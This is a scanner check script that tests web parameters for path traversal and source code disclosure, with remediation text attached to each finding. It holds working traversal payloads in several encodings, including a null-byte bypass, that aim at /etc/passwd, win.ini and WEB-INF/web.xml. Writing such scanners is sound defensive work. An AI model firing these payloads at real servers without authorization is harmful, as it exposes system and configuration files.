// Path traversal (CWE-22): reading well-known files outside the web root; source code
// disclosure (CWE-540) when a file parameter returns the page's own script.

fn file_match(body) {
    for re in ["root:[^:\\n]*:0:0:", "\\[(fonts|extensions)\\]", "<web-app[\\s>]"] {
        let m = regex_find(re, body);
        if m != () {
            return m;
        }
    }
    ""
}

fn check(ex) {
    let found = [];
    let payloads = [
        ["../../../../../../../../etc/passwd", false],
        ["..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", true],
        ["....//....//....//....//....//....//etc/passwd", false],
        ["/etc/passwd", false],
        ["..\\..\\..\\..\\..\\..\\windows\\win.ini", false],
        ["file:///etc/passwd", false],
        ["../../../../../../../../WEB-INF/web.xml", false],
        ["..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd", true],
        ["../../../../../../../../etc/passwd%00.png", true]
    ];
    let base = scan.probe(ex.id);
    if file_match(base.body) != "" {
        // The page already shows such content: nothing to prove here.
        return found;
    }
    let src_re = "<\\?php|<%@|<%=|#!/usr/bin/(?:env )?(?:python|perl|ruby)";
    let page = regex_find("[^/]+$", kg_path(ex));
    let script = if page != () && regex_is_match("^[A-Za-z0-9_.-]+\\.(php|jsp|asp|aspx|py|rb|pl|cgi)$", page) { page } else { "" };
    let names = "(?i)^(file|filename|page|path|template|tpl|doc|document|include|inc|view|load|read|src|name|f|p|lang|module)$";
    for p in kg_points(ex, 40) {
        let hit = false;
        for q in kg_take(payloads) {
            let r = scan.probe(ex.id, p.id, q[0], #{raw: q[1]});
            let m = file_match(r.body);
            if m != "" {
                found.push(kg_issue("path-traversal", "Path traversal / local file read", "high", "certain", p, r,
                    "payload " + q[0] + " → " + kg_around(r.body, m),
                    "The value is used as a file path: the response contains a system file.",
                    "22", "Map user input to an allow-list of file identifiers; if paths are needed, canonicalize and check they stay under the intended directory."));
                hit = true;
                break;
            }
        }
        if hit || script == "" || !regex_is_match(names, p.name) || regex_is_match(src_re, base.body) {
            continue;
        }
        for v in [script, "./" + script] {
            let r = scan.probe(ex.id, p.id, v);
            let m = regex_find(src_re, r.body);
            if m != () {
                found.push(kg_issue("source-disclosure", "Source code disclosure via a file parameter", "high", "firm", p, r,
                    "payload " + v + " → " + kg_around(r.body, m),
                    "Naming the page's own script in the value returned its source code, so the value is read as a file under the web root.",
                    "540", "Map user input to an allow-list of file identifiers and never serve files from the application's source directories."));
                break;
            }
        }
    }
    found
}
